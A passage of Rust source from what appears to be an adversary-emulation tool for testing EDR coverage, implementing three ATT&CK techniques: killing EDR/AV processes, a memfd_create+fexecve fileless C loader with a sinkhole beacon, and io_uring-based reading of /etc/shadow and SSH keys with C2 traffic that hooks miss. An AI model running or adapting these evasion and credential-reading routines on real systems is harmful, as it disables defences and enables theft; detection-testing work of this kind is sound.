                    technique_id: self.info().id,
                    success: true,
                    message: format!(
                        "DRY RUN: would issue ~{} EDR-termination commands across {} target names",
                        targets.len() * 3,
                        targets.len()
                    ),
                    artifacts: vec![],
                    cleanup_required: false,
                });
            }

            info!("Starting T1562.001 -- Disable or Modify Tools (session {session_id})");
            info!("Targeting {} EDR / AV process names", targets.len());
            let mut log = match crate::utils::create_private_log(&log_path) {
                Ok(f) => f,
                Err(e) => {
                    return Err(format!("Failed to create log file {log_path}: {e}"));
                }
            };
            let _ = writeln!(
                log,
                "# T1562.001 Disable or Modify Tools -- session {session_id} -- {}\n",
                chrono::Local::now().to_rfc3339()
            );

            let mut attempts = 0usize;
            let mut successes = 0usize;
            for target in &targets {
                info!("  [-->] Targeting {target}");
                let _ = writeln!(log, "[target] {target}");

                // 1. pkill -f
                attempts += 1;
                match Command::new("pkill").args(["-f", target]).output().await {
                    Ok(o) => {
                        let ec = o.status.code().unwrap_or(-1);
                        let _ = writeln!(log, "  pkill -f {target}        -> exit {ec}");
                        if o.status.success() {
                            successes += 1;
                            warn!(
                                "  [!] pkill -f {target} succeeded -- agent may have been terminated"
                            );
                        } else {
                            info!("  [OK] pkill -f {target} exit={ec} (no matching process)");
                        }
                    }
                    Err(e) => {
                        let _ = writeln!(log, "  pkill -f {target}        -> spawn error: {e}");
                        info!("  pkill spawn error for {target}: {e}");
                    }
                }

                // 2. systemctl stop
                attempts += 1;
                match Command::new("systemctl")
                    .args(["stop", target])
                    .output()
                    .await
                {
                    Ok(o) => {
                        let ec = o.status.code().unwrap_or(-1);
                        let _ = writeln!(log, "  systemctl stop {target}  -> exit {ec}");
                        if o.status.success() {
                            successes += 1;
                            warn!(
                                "  [!] systemctl stop {target} succeeded -- service may have been stopped"
                            );
                        } else {
                            info!(
                                "  [OK] systemctl stop {target} exit={ec} (no such unit / not running)"
                            );
                        }
                    }
                    Err(e) => {
                        let _ = writeln!(log, "  systemctl stop {target}  -> spawn error: {e}");
                        info!("  systemctl spawn error for {target}: {e}");
                    }
                }

                // 3. kill -9 $(pgrep <target>) -- guarded: only run if pgrep
                //    actually returned at least one PID.  Avoids `kill -9` with
                //    an empty argument list (which would error).
                attempts += 1;
                match Command::new("pgrep").arg(target).output().await {
                    Ok(o) if o.status.success() && !o.stdout.is_empty() => {
                        let pids: Vec<String> = String::from_utf8_lossy(&o.stdout)
                            .lines()
                            .map(|l| l.trim().to_string())
                            .filter(|l| !l.is_empty() && l.chars().all(|c| c.is_ascii_digit()))
                            .collect();
                        if pids.is_empty() {
                            let _ = writeln!(log, "  pgrep {target}           -> stdout but no PIDs");
                            info!("  [OK] pgrep {target}: no usable PIDs");
                            continue;
                        }
                        let mut args = vec!["-9".to_string()];
                        args.extend(pids.iter().cloned());
                        match Command::new("kill").args(&args).output().await {
                            Ok(ko) => {
                                let ec = ko.status.code().unwrap_or(-1);
                                let _ = writeln!(
                                    log,
                                    "  kill -9 {}      -> exit {ec}",
                                    pids.join(" ")
                                );
                                if ko.status.success() {
                                    successes += 1;
                                    warn!(
                                        "  [!] kill -9 {} succeeded -- process(es) for {target} terminated",
                                        pids.join(" ")
                                    );
                                } else {
                                    info!("  [OK] kill -9 {target} exit={ec}");
                                }
                            }
                            Err(e) => {
                                let _ = writeln!(log, "  kill -9 spawn error: {e}");
                                info!("  kill -9 spawn error for {target}: {e}");
                            }
                        }
                    }
                    Ok(_) => {
                        let _ = writeln!(log, "  pgrep {target}           -> no match (skip kill -9)");
                        info!("  [OK] pgrep {target}: no match, kill -9 skipped");
                    }
                    Err(e) => {
                        let _ = writeln!(log, "  pgrep {target}           -> spawn error: {e}");
                        info!("  pgrep spawn error for {target}: {e}");
                    }
                }
            }

            let summary = format!(
                "T1562.001 complete: {} attempts across {} target names, {} succeeded.  \
                 Log: {log_path}",
                attempts,
                targets.len(),
                successes,
            );
            info!("{summary}");
            let _ = writeln!(log, "\n{summary}");

            Ok(SimulationResult {
                technique_id: self.info().id,
                success: true,
                message: summary,
                artifacts: vec![log_path],
                cleanup_required: true,
            })
        })
    }

    fn cleanup<'a>(&'a self, artifacts: &'a [String]) -> CleanupFuture<'a> {
        Box::pin(async move {
            // The technique has no persistent system-state side effects -- if it
            // succeeded in stopping a real EDR agent, that agent will be brought
            // back up by its supervisor (systemd) or by the operator.  All we
            // own is the log file.
            remove_artifacts(artifacts)?;
            info!("[T1562.001] Cleanup complete (no system-state to revert)");
            Ok(())
        })
    }
}

// ---------------------------------------------------------------------------
// T1620 -- Reflective Code Loading via memfd_create + fexecve
// ---------------------------------------------------------------------------
//
// Canonical 2025-2026 fileless ELF execution pattern used by BPFDoor,
// Symbiote, and virtually every modern Linux implant.  Runs an ELF entirely
// from anonymous memory, bypassing file-based detection (YARA, AV signature
// scans, inotify watches on disk-write paths).
//
// The technique writes a small C loader to /tmp, compiles it with gcc, then
// runs it.  The loader:
//   1. opens /bin/true (always present on Linux)
//   2. creates an anonymous in-memory fd via
//        syscall(SYS_memfd_create, "", MFD_CLOEXEC)
//      An empty name string is the strongest fingerprint EDR rules key on --
//      benign uses of memfd_create almost always pass a descriptive name.
//   3. copies the ELF bytes from /bin/true into the memfd
//   4. fexecve(fd, argv, envp) to execute the in-memory ELF
//
// The detection signal is the memfd_create("", MFD_CLOEXEC) + fexecve
// syscall pair from a process whose backing file is not in /usr/bin or
// /usr/sbin.  The payload itself is benign (/bin/true) -- this technique
// is a faithful telemetry generator, not a functional implant.
//

/// A payload_path to load and run: a file only root or the caller can
/// change, whose name fits a C string as it is.
fn loader_payload(path: &str) -> Result<String, String> {
    let real = trusted_file(Path::new(path)).map_err(|e| format!("payload_path refused: {e}"))?;
    let real = real.to_string_lossy().into_owned();
    if real.chars().any(|c| c.is_control() || matches!(c, '"' | '\\' | '?')) {
        return Err(format!("payload_path refused: {real:?} cannot be written in a C string"));
    }
    Ok(real)
}

pub struct ReflectiveCodeLoading {}

#[async_trait]
impl AttackTechnique for ReflectiveCodeLoading {
    // Compiles a loader.c then memfd_create+fexecve's it; gcc compile failure or
    // absence returns Err (no fallback), so skip cleanly when gcc is missing.
    fn required_tools(&self) -> Vec<&'static str> {
        vec!["gcc"]
    }

    fn info(&self) -> Technique {
        Technique {
            id: "T1620".to_string(),
            name: "Reflective Code Loading (memfd_create)".to_string(),
            description: "Compiles a small C loader to /tmp and runs it.  The \
                          loader uses syscall(SYS_memfd_create, \"\", MFD_CLOEXEC) \
                          and fexecve() to execute a payload purely from \
                          anonymous memory, bypassing every file-based detection \
                          layer.  This is the canonical 2025-2026 fileless ELF \
                          execution pattern -- used by BPFDoor variants, \
                          Symbiote, and virtually every modern Linux implant.  \
                          By default the loaded payload is a small compiled \
                          beacon that opens one TCP connection to the sinkhole \
                          and exits -- closer to real fileless-malware \
                          beaconing than an inert binary, while still touching \
                          only owned infrastructure.  The detection signal is \
                          the syscall pair itself, not the payload.  Fully \
                          reversible: cleanup removes the C sources, the \
                          compiled binaries and the session directory under \
                          /tmp."
                .to_string(),
            category: "defense_evasion".to_string(),
            parameters: vec![
                TechniqueParameter {
                    name: "payload_path".to_string(),
                    description: "Path to the on-disk ELF whose bytes will be \
                                  loaded into the memfd and fexecve'd.  Must be \
                                  an executable the loader has read access to.  \
                                  Default: a freshly-compiled beacon that \
                                  connects once to the sinkhole and exits (falls \
                                  back to /bin/true if that compile fails).  \
                                  Refused if anyone but root or you could \
                                  change it."
                        .to_string(),
                    required: false,
                    default: None,
                },
            ],
            detection: "Monitor for: memfd_create() syscalls with an empty name \
                        argument (benign use almost always supplies a descriptive \
                        name); fexecve() from a process whose executable backing \
                        is /memfd:... rather than an on-disk path; process exec \
                        events where /proc/[pid]/exe resolves to \
                        /memfd:<anything> (deleted); gcc invocations that \
                        produce binaries under /tmp followed immediately by \
                        execution of those binaries.  Detection rules from \
                        Elastic, Falco and Sysdig all cover the memfd_create + \
                        fexecve pair natively.".to_string(),
            cleanup_support: true,
            platforms: vec!["Linux".to_string()],
            permissions: vec![],
            voltron_only: false,
            matrix: Matrix::Enterprise,
        }
    }

    fn execute<'a>(&'a self, config: &'a TechniqueConfig, dry_run: bool) -> ExecuteFuture<'a> {
        Box::pin(async move {
            let session_id = Uuid::new_v4().to_string().replace('-', "");
            const WORK_DIR: &str = "/tmp/signalbench_t1620";
            let mut run = RunFiles::new();
            let work_dir = if dry_run {
                format!("{WORK_DIR}_<random>")
            } else {
                run.dir(None, WORK_DIR)?
            };
            let src_path = format!("{work_dir}/loader.c");
            let bin_path = format!("{work_dir}/loader");
            let beacon_src_path = format!("{work_dir}/beacon.c");
            let beacon_bin_path = format!("{work_dir}/beacon_bin");

            let payload_override = match param(config, "payload_path") {
                Some(p) => Some(loader_payload(&p)?),
                None => None,
            };
            let using_default_beacon = payload_override.is_none();
            let mut payload_path = payload_override.unwrap_or_else(|| beacon_bin_path.clone());

            if dry_run {
                info!("[DRY RUN] T1620 would:");
                info!("[DRY RUN]   1. mkdir {work_dir}");
                if using_default_beacon {
                    info!(
                        "[DRY RUN]   2. compile a small beacon payload (connects once to the sinkhole, exits) as the default memfd payload"
                    );
                }
                info!("[DRY RUN]   3. write loader.c (memfd_create + fexecve pattern)");
                info!("[DRY RUN]   4. gcc -o loader loader.c");
                info!(
                    "[DRY RUN]   5. execute ./loader, which loads {payload_path} into memfd and runs it"
                );
                info!("[DRY RUN]   6. cleanup removes {work_dir} entirely");
                return Ok(SimulationResult {
                    technique_id: self.info().id,
                    success: true,
                    message: format!(
                        "DRY RUN: would compile + run a memfd_create+fexecve loader against {payload_path}"
                    ),
                    artifacts: vec![],
                    cleanup_required: false,
                });
            }

            info!("Starting T1620 -- Reflective Code Loading (session {session_id})");

            // Phase 1b: compile the default beacon payload unless the operator
            // supplied their own payload_path.  Opens one TCP connection to
            // the sinkhole and exits -- closer to real fileless-malware
            // beaconing (BPFDoor/Symbiote pattern) than the previously inert
            // /bin/true, while still touching only owned infrastructure.
            // Falls back to /bin/true if the beacon fails to compile so the
            // loader phase still has a valid payload to load.
            if using_default_beacon {
                let sinkhole_ip = crate::techniques::resolve_sinkhole_ip().await;
                let beacon_src = format!(
                    r#"// SignalBench T1620 default beacon payload.
// Opens one TCP connection to the sinkhole and exits.  Loaded via
// memfd_create+fexecve by loader.c in place of an inert binary.
#include <string.h>
#include <unistd.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>

int main(void) {{
    int sock = socket(AF_INET, SOCK_STREAM, 0);
    if (sock < 0) {{
        return 1;
    }}

    struct sockaddr_in addr;
    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_port = htons(80);
    if (inet_pton(AF_INET, "{sinkhole_ip}", &addr.sin_addr) != 1) {{
        close(sock);
        return 2;
    }}

    if (connect(sock, (struct sockaddr *)&addr, sizeof(addr)) == 0) {{
        const char *req =
            "GET /sb-t1620-beacon HTTP/1.0\r\nHost: signalbench-t1620.sigre.xyz\r\n\r\n";
        write(sock, req, strlen(req));
    }}

    close(sock);
    return 0;
}}
"#
                );

                if let Err(e) = run.write(&beacon_src_path, beacon_src.as_bytes()) {
                    warn!("Failed to write beacon.c at {beacon_src_path}: {e} -- falling back to /bin/true");
                    payload_path = "/bin/true".to_string();
                } else {
                    let beacon_compile = Command::new("gcc")
                        .args(["-O2", "-Wall", "-o", &beacon_bin_path, &beacon_src_path])
                        .output()
                        .await;

                    match beacon_compile {
                        Ok(o) if o.status.success() => {
                            info!("  [OK] Beacon payload compiled at {beacon_bin_path}");
                        }
                        Ok(o) => {
                            let stderr = String::from_utf8_lossy(&o.stderr).to_string();
                            warn!("Beacon compile failed, falling back to /bin/true: {stderr}");
                            payload_path = "/bin/true".to_string();
                        }
                        Err(e) => {
                            warn!("Failed to spawn gcc for beacon: {e} -- falling back to /bin/true");
                            payload_path = "/bin/true".to_string();
                        }
                    }
                }
            }

            // Phase 2: write the C source.
            //
            // The loader uses the raw syscall for memfd_create because libc's
            // memfd_create wrapper is glibc-only and gates on _GNU_SOURCE.
            // SYS_memfd_create is exported from <sys/syscall.h> on every
            // mainstream Linux libc, so the source builds on any arch glibc
            // (or musl) supports.
            let loader_src = format!(
                r#"// SignalBench T1620 reflective-code-loading PoC.
// Loads {payload_path} into an anonymous memfd and fexecve's it.
// Detection signal: memfd_create("", MFD_CLOEXEC) + fexecve syscall pair.

#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <sys/syscall.h>
#include <sys/mman.h>

#ifndef MFD_CLOEXEC
#define MFD_CLOEXEC 0x0001U
#endif

int main(int argc, char **argv, char **envp) {{
    (void)argc; (void)argv;

    const char *src_path = "{payload_path}";
    int src = open(src_path, O_RDONLY);
    if (src < 0) {{
        perror("open payload");
        return 10;
    }}

    // Empty name is the fingerprint EDR rules key on -- benign uses
    // almost always pass a descriptive name.
    int fd = (int)syscall(SYS_memfd_create, "", MFD_CLOEXEC);
    if (fd < 0) {{
        perror("memfd_create");
        close(src);
        return 11;
    }}

    char buf[4096];
    ssize_t n;
    while ((n = read(src, buf, sizeof(buf))) > 0) {{
        ssize_t w = 0;
        while (w < n) {{
            ssize_t k = write(fd, buf + w, (size_t)(n - w));
            if (k < 0) {{
                perror("write to memfd");
                close(src); close(fd);
                return 12;
            }}
            w += k;
        }}
    }}
    close(src);

    char *new_argv[] = {{ (char *)"signalbench-t1620", NULL }};
    char *new_envp[] = {{ NULL }};
    (void)envp;

    fexecve(fd, new_argv, new_envp);

    // If we reach here, fexecve failed.
    perror("fexecve");
    close(fd);
    return 13;
}}
"#
            );

            run.write(&src_path, loader_src.as_bytes())?;
            info!("  [-->] Wrote loader source: {src_path}");

            // Phase 3: compile with gcc.
            info!("  [-->] Compiling loader with gcc...");
            let compile_output = Command::new("gcc")
                .args(["-O2", "-Wall", "-o", &bin_path, &src_path])
                .output()
                .await;

            match compile_output {
                Ok(o) if o.status.success() => {
                    info!("  [OK] Loader compiled at {bin_path}");
                }
                Ok(o) => {
                    let stderr = String::from_utf8_lossy(&o.stderr).to_string();
                    return Err(format!(
                        "gcc failed (exit {}): {stderr}",
                        o.status.code().unwrap_or(-1)
                    ));
                }
                Err(e) => {
                    return Err(format!(
                        "Failed to spawn gcc: {e}.  Is the gcc binary installed?"
                    ));
                }
            }

            // Phase 4: execute the loader (wrapped in timeout for safety).
            info!("  [-->] Executing loader (memfd_create + fexecve {payload_path})");
            let run_output = Command::new("timeout")
                .args(["5", &bin_path])
                .output()
                .await;

            let (run_ec, run_stderr) = match run_output {
                Ok(o) => (
                    o.status.code().unwrap_or(-1),
                    String::from_utf8_lossy(&o.stderr).to_string(),
                ),
                Err(e) => {
                    warn!("Loader spawn error: {e}");
                    (-1, e.to_string())
                }
            };

            let summary = format!(
                "T1620 Reflective Code Loading complete: loader compiled at {bin_path}, \
                 executed with exit={run_ec}, payload={payload_path}.  Work dir: {work_dir}"
            );
            info!("{summary}");
            if !run_stderr.is_empty() && run_ec != 0 {
                info!("  loader stderr: {}", run_stderr.trim());
            }

            Ok(SimulationResult {
                technique_id: self.info().id,
                success: run_ec == 0,
                message: summary,
                artifacts: run.finish(),
                cleanup_required: true,
            })
        })
    }

    fn cleanup<'a>(&'a self, artifacts: &'a [String]) -> CleanupFuture<'a> {
        Box::pin(async move {
            info!("[T1620] Cleaning up reflective-code-loading artefacts...");

            remove_artifacts(artifacts)?;
            info!("[T1620] Cleanup complete");
            Ok(())
        })
    }
}

// =============================================================================
// T1106-IOURING: io_uring Syscall-less Recon & C2 (RingReaper pattern)
// =============================================================================
// Performs real post-exploitation I/O -- local-system data reads, host recon,
// and a C2 connect+beacon -- entirely through io_uring submission/completion
// rings.  The classic syscalls an EDR hooks (openat, read, connect, recvfrom,
// statx) never fire, so a purely syscall-hooking sensor is blind to all of it.
// Recreates the technique popularised by the RingReaper agent (Aug 2025).
//
// Every host operation is read-only; the single network egress targets the
// SignalBench sinkhole.  Nothing is persisted -- fully reversible.

/// Common SUID binaries probed (read-only, via io_uring Statx) for the setuid
/// bit -- the privesc-recon step of the RingReaper pattern.
const T1106_SUID_CANDIDATES: &[&str] = &[
    "/usr/bin/sudo",
    "/usr/bin/passwd",
    "/usr/bin/mount",
    "/usr/bin/umount",
    "/usr/bin/su",
    "/usr/bin/chsh",
    "/usr/bin/chfn",
    "/usr/bin/newgrp",
    "/usr/bin/pkexec",
    "/bin/ping",
];

/// One-line C2 beacon sent to the sinkhole over io_uring (IORING_OP_SEND).
/// Shaped as a minimal HTTP/1.0 request so the sinkhole's HTTP handler logs it,
/// giving server-side confirmation that the io_uring connect/send completed.
const T1106_BEACON: &[u8] = b"GET /t1106-iouring HTTP/1.0\r\nHost: signalbench-iouring.sigre.xyz\r\nUser-Agent: signalbench-ringreaper/1.0\r\n\r\n";

/// Second-channel beacon sent via IORING_OP_WRITE on the same sinkhole socket.
/// Distinct path so the sinkhole log can distinguish Send vs Write opcodes --
/// useful for verifying the EDR rule matches on the Write opcode, not only on
/// Send/Recv (an early-gen io_uring detection gap).
const T1106_BEACON_WRITE: &[u8] = b"GET /t1106-iouring-write HTTP/1.0\r\nHost: signalbench-iouring.sigre.xyz\r\nUser-Agent: signalbench-ringreaper/1.0 (write)\r\n\r\n";

/// Benign read-only commands spawned in Pass B.  Their stdout is piped and read
/// back through io_uring (IORING_OP_READ on the pipe fd) -- mirroring the
/// published RingReaper behaviour of using the ring to exfiltrate child-process
/// output even though the child itself is spawned with the conventional
/// fork+execve syscall pair (the kernel has no IORING_OP_EXEC at present).
const T1106_RECON_COMMANDS: &[(&str, &[&str])] = &[
    ("/usr/bin/whoami", &[]),
    ("/usr/bin/id", &[]),
    ("/bin/hostname", &[]),
    ("/bin/uname", &["-a"]),
];

// statx ABI constants, hard-coded because libc does not export `statx`,
// STATX_MODE, or AT_STATX_SYNC_AS_STAT on all targets (notably musl).  These
// are stable Linux UAPI values.  `struct statx` is a fixed 256-byte structure
// whose stx_mode field is a u16 at byte offset 28.
const T1106_STATX_BUF_LEN: usize = 256;
const T1106_STATX_MODE_OFFSET: usize = 28;
const T1106_STATX_MASK_MODE: u32 = 0x0000_0002; // STATX_MODE
const T1106_AT_STATX_SYNC_AS_STAT: i32 = 0x0000; // AT_STATX_SYNC_AS_STAT
const T1106_S_ISUID: u32 = 0o4000; // setuid bit

/// Build an io_uring ring, preferring SQPOLL mode so the kernel polls the
/// submission queue on a dedicated thread (`iou-sqp-<pid>`) and eliminates
/// per-op `io_uring_enter` syscalls entirely.  Falls back to the standard
/// (non-polling) ring on any setup error -- typically `EPERM` on kernels
/// < 5.13 without `CAP_SYS_NICE`.  Returns the established ring together with
/// a static label of the mode that was actually selected, for reporting back
/// to the operator.
///
/// We deliberately do NOT hide the SQPOLL kernel thread: its visibility in
/// `ps`/`top` is part of the coverage signal the defender is meant to see.
fn t1106_build_ring(entries: u32) -> Result<(io_uring::IoUring, &'static str), std::io::Error> {
    // SQPOLL idle interval: 2s.  Long enough that the poll thread does not
    // churn CPU between recon steps, short enough that it stays warm across
    // the technique's short lifetime.
    match io_uring::IoUring::builder().setup_sqpoll(2000).build(entries) {
        Ok(r) => Ok((r, "sqpoll")),
        Err(_) => io_uring::IoUring::new(entries).map(|r| (r, "standard")),
    }
}

/// Submit a chain of SQEs in a SINGLE `io_uring_enter` and return their raw
/// CQE results in submission order.  All but the final entry are linked with
/// `IOSQE_IO_LINK` so the kernel runs them as an ordered chain and aborts any
/// successor of a failed link (`ECANCELED`) -- which is exactly what we want
/// for sequences whose later steps make no sense if the earlier one failed
/// (e.g. C2 `Connect → Send → Recv`).
fn t1106_ring_submit_chain(
    ring: &mut io_uring::IoUring,
    entries: &[io_uring::squeue::Entry],
    label: &str,
) -> Result<Vec<i32>, String> {
    if entries.is_empty() {
        return Ok(Vec::new());
    }
    let n = entries.len();
    let limit = io_uring::types::Timespec::new().sec(T1106_OP_SECS);
    // SAFETY: every buffer / CString / sockaddr an entry refers to is kept
    // alive by the caller, and `limit` here, until this function returns; the
    // kernel is done with them by then, as the loop below ends when every
    // operation has completed or been cancelled.
    unsafe {
        let mut sq = ring.submission();
        for (i, e) in entries.iter().enumerate() {
            // Each operation is linked to a timeout of its own (cancelled
            // with -ECANCELED when it runs out: a server that never answers,
            // or a FIFO nobody writes to, does not hold the run), and that
            // to the next operation: the kernel runs them in order and
            // short-circuits successors of a failed link.
            let op = e.clone().flags(io_uring::squeue::Flags::IO_LINK).user_data(i as u64);
            let timer = io_uring::opcode::LinkTimeout::new(&limit)
                .build()
                .user_data(T1106_TIMER);
            let timer = if i + 1 < n {
                timer.flags(io_uring::squeue::Flags::IO_LINK)
            } else {
                timer
            };
            sq.push(&op)
                .and_then(|()| sq.push(&timer))
                .map_err(|_| format!("{label}: submission queue full at link {i}"))?;
        }
    }
    let mut out = vec![-libc::ECANCELED; n];
    // Every entry, timers included, completes once.  A signal this thread
    // happens to take (a child's SIGCHLD) ends the wait early, and the kernel
    // would still write into the caller's buffers: wait again until all are in.
    let mut done = 0;
    while done < 2 * n {
        match ring.submit_and_wait(2 * n - done) {
            Ok(_) => {}
            Err(e) if e.kind() == std::io::ErrorKind::Interrupted => {}
            Err(e) => return Err(format!("{label}: submit_and_wait({}) failed: {e}", 2 * n - done)),
        }
        for cqe in ring.completion() {
            done += 1;
            if let Some(result) = usize::try_from(cqe.user_data()).ok().and_then(|i| out.get_mut(i)) {
                *result = cqe.result();
            }
        }
    }
    Ok(out)
}

/// The longest any one io_uring operation waits.
const T1106_OP_SECS: u64 = 10;
/// The user_data of the timeouts, so their completions are not taken for an
/// operation's.
const T1106_TIMER: u64 = u64::MAX;

/// Submits one prepared SQE and returns its CQE result (>= 0 on success,
/// negative -errno on failure, -ECANCELED after `T1106_OP_SECS`).
fn t1106_ring_submit(
    ring: &mut io_uring::IoUring,
    entry: &io_uring::squeue::Entry,
    label: &str,
) -> Result<i32, String> {
    t1106_ring_submit_chain(ring, std::slice::from_ref(entry), label).map(|r| r[0])
}

/// Spawns `cmd` with the given `args` and reads its stdout back through the
/// io_uring ring (IORING_OP_READ on the child's pipe fd).  The spawn itself
/// still uses the conventional `fork+execve` syscalls -- the kernel exposes
/// no IORING_OP_EXEC -- but every byte of the command's output crosses the
/// io_uring channel rather than a `read(2)` syscall, matching the published
/// RingReaper behaviour of using the ring to exfiltrate child-process output.
///
/// Returns (first stdout line, total bytes read) on success.  The child is
/// always reaped before returning so no zombies are left.
fn t1106_iouring_read_command_output(
    ring: &mut io_uring::IoUring,
    cmd: &str,
    args: &[&str],
    ud: u64,
    buf: &mut [u8],
) -> Result<(String, usize), String> {
    use io_uring::{opcode, types};
    use std::os::unix::io::AsRawFd;
    use crate::utils::subprocess::StdCommand as Command;
    use std::process::Stdio;

    let mut child = Command::new(cmd)
        .args(args)
        .stdin(Stdio::null())
        .stdout(Stdio::piped())
        .stderr(Stdio::null())
        .spawn()
        .map_err(|e| format!("{cmd}: spawn failed: {e}"))?;

    let stdout = child
        .stdout
        .as_mut()
        .ok_or_else(|| format!("{cmd}: stdout pipe unavailable"))?;
    let fd = stdout.as_raw_fd();

    let read = opcode::Read::new(types::Fd(fd), buf.as_mut_ptr(), buf.len() as u32)
        .build()
        .user_data(ud);
    let n = t1106_ring_submit(ring, &read, &format!("ring-read {cmd} stdout"));

    // Stop the child if it has not ended, and reap it whatever the read
    // came to.
    let _ = child.kill();
    let _ = child.wait();
    let n = n?;

    if n < 0 {
        return Err(format!("{cmd}: ring read failed (errno {})", -n));
    }
    let bytes = n as usize;
    let first_line = buf[..bytes.min(buf.len())]
        .split(|b| *b == b'\n')
        .next()
        .map(|line| String::from_utf8_lossy(line).trim().to_string())
        .unwrap_or_default();
    Ok((first_line, bytes))
}

/// Reads up to `buf.len()` bytes of `path` purely via io_uring (OpenAt + Read +
/// Close).  Returns the number of bytes read into `buf`, or an error string.
fn t1106_iouring_read_file(
    ring: &mut io_uring::IoUring,
    path: &str,
    ud_base: u64,
    buf: &mut [u8],
) -> Result<usize, String> {
    use io_uring::{opcode, types};
    use std::ffi::CString;

    let cpath = CString::new(path).map_err(|e| format!("{path}: bad path: {e}"))?;
    let openat = opcode::OpenAt::new(types::Fd(libc::AT_FDCWD), cpath.as_ptr())
        .flags(libc::O_RDONLY)
        .build()
        .user_data(ud_base);
    let fd = t1106_ring_submit(ring, &openat, &format!("openat {path}"))?;
    if fd < 0 {
        return Err(format!("openat {path} failed (errno {})", -fd));
    }

    let read = opcode::Read::new(types::Fd(fd), buf.as_mut_ptr(), buf.len() as u32)
        .build()
        .user_data(ud_base + 1);
    let read_res = t1106_ring_submit(ring, &read, &format!("read {path}"));

    // Always close the fd, even if the read failed.
    let close = opcode::Close::new(types::Fd(fd))
        .build()
        .user_data(ud_base + 2);
    let _ = t1106_ring_submit(ring, &close, &format!("close {path}"));

    let n = read_res?;
    if n < 0 {
        return Err(format!("read {path} failed (errno {})", -n));
    }
    Ok(n as usize)
}

pub struct IoUringEvasion {}

#[async_trait]
impl AttackTechnique for IoUringEvasion {
    fn info(&self) -> Technique {
        Technique {
            id: "T1106-IOURING".to_string(),
            name: "io_uring Syscall-less Recon & C2 (RingReaper)".to_string(),
            description: "Recreates the io_uring EDR-evasion technique popularised \
                          by the RingReaper post-exploitation agent (Aug 2025).  \
                          Drives real post-exploitation I/O ENTIRELY through \
                          io_uring submission/completion rings -- reading sensitive \
                          files (/etc/passwd T1005; /etc/shadow + /root/.ssh/id_* \
                          when root T1003.008/T1552.004); enumerating connections \
                          (/proc/net/tcp T1049) and logged-in users (utmp T1033); \
                          statx-probing common SUID binaries for privesc recon; \
                          a chained Connect->Send->Recv C2 exchange plus a separate \
                          IORING_OP_WRITE second-channel beacon to the SignalBench \
                          sinkhole (T1106 Native API); and reading the stdout of \
                          benign recon commands (whoami/id/hostname/uname -a) back \
                          through the ring (IORING_OP_READ on the pipe fd).  \
                          Prefers SQPOLL ring mode so the kernel polls the SQ on a \
                          dedicated thread (iou-sqp-<pid>) and userspace makes ZERO \
                          io_uring_enter syscalls for in-flight ops -- falls back \
                          to standard mode if SQPOLL setup is refused (CAP_SYS_NICE \
                          missing on kernels < 5.13).  Because the work is driven \
                          by the ring rather than openat/read/connect/recvfrom/ \
                          statx/write syscalls, a sensor that only hooks syscalls \
                          sees NONE of it.  This is the current (2025) Linux EDR \
                          blind spot, so the technique doubles as a coverage test: \
                          it tells the operator whether their XDR/EDR observes \
                          io_uring at all.  Every host operation is read-only; the \
                          only egress targets the sinkhole; fully reversible -- \
                          cleanup removes the one /tmp session log.  Requires a \
                          kernel >= 5.6 with io_uring enabled (>= 5.13 for \
                          unprivileged SQPOLL)."
                .to_string(),
            category: "defense_evasion".to_string(),
            parameters: vec![TechniqueParameter {
                name: "target_file".to_string(),
                description: "Sensitive file read via io_uring OpenAt+Read (Data \
                              from Local System).  Read-only.  Default: /etc/passwd"
                    .to_string(),
                required: false,
                default: Some("/etc/passwd".to_string()),
            }],
            detection: "The detection signal is the io_uring channel itself, not a \
                        payload.  Monitor for: io_uring_setup() at process start \
                        (the SQPOLL ring spawns a kernel thread visible as \
                        'iou-sqp-<pid>' in ps/top -- a strong IoC by itself); \
                        io_uring_enter() syscalls (zero under SQPOLL, expect a \
                        small bounded count under standard mode); processes \
                        holding anonymous [io_uring] inode fds in /proc/[pid]/fd; \
                        a conspicuous ABSENCE of openat/read/connect/recvfrom/ \
                        statx/write syscalls for activity that demonstrably \
                        touched files and the network (the tell-tale gap); \
                        coverage of the IORING_OP_WRITE opcode in addition to \
                        Send/Recv (an early-gen rule gap exercised by the \
                        second-channel beacon); eBPF/KRSI-LSM, Falco and Tetragon \
                        io_uring rules.  IMPORTANT: classic syscall hooking and \
                        seccomp-syscall auditing will NOT see this technique -- if \
                        your sensor raises nothing, that is the coverage gap being \
                        measured.  Hardened hosts can neutralise it entirely via \
                        sysctl kernel.io_uring_disabled=2."
                .to_string(),
            cleanup_support: true,
            platforms: vec!["Linux".to_string()],
            permissions: vec![],
            voltron_only: false,
            matrix: Matrix::Enterprise,
        }
    }

    fn execute<'a>(&'a self, config: &'a TechniqueConfig, dry_run: bool) -> ExecuteFuture<'a> {
        Box::pin(async move {
            use io_uring::{opcode, types};
            use std::ffi::CString;

            let default_target = "/etc/passwd".to_string();
            let target_file = config
                .parameters
                .get("target_file")
                .unwrap_or(&default_target)
                .clone();

            let session_id = Uuid::new_v4().to_string().replace('-', "");
            const WORK_DIR: &str = "/tmp/signalbench_t1106";

            if dry_run {
                info!(
                    "[DRY RUN] T1106-IOURING would, ENTIRELY via io_uring SQEs (no openat/read/connect/recv/statx/write syscalls):"
                );
                info!("[DRY RUN]   0. Build ring preferring SQPOLL (kernel poll thread iou-sqp-<pid>); fall back to standard");
                info!("[DRY RUN]   1. OpenAt+Read+Close {target_file} (Data from Local System / T1005)");
                info!("[DRY RUN]   2. OpenAt+Read /proc/net/tcp (Network Connections Discovery / T1049)");
                info!("[DRY RUN]   3. OpenAt+Read utmp (System Owner/User Discovery / T1033)");
                info!("[DRY RUN]   3b. Root only: OpenAt+Read /etc/shadow (T1003.008) + first /root/.ssh/id_* (T1552.004)");
                info!(
                    "[DRY RUN]   4. Statx over {} common SUID binaries (privesc recon)",
                    T1106_SUID_CANDIDATES.len()
                );
                info!(
                    "[DRY RUN]   4b. Spawn {} read-only commands (whoami/id/hostname/uname -a) and read their stdout back through the ring (IORING_OP_READ on the pipe fd)",
                    T1106_RECON_COMMANDS.len()
                );
                info!("[DRY RUN]   5. Chained Connect->Send->Recv to the sinkhole + OP_WRITE second-channel beacon (C2 over io_uring / T1106 Native API)");
                info!("[DRY RUN]   cleanup removes {WORK_DIR}_<random>");
                return Ok(SimulationResult {
                    technique_id: self.info().id,
                    success: true,
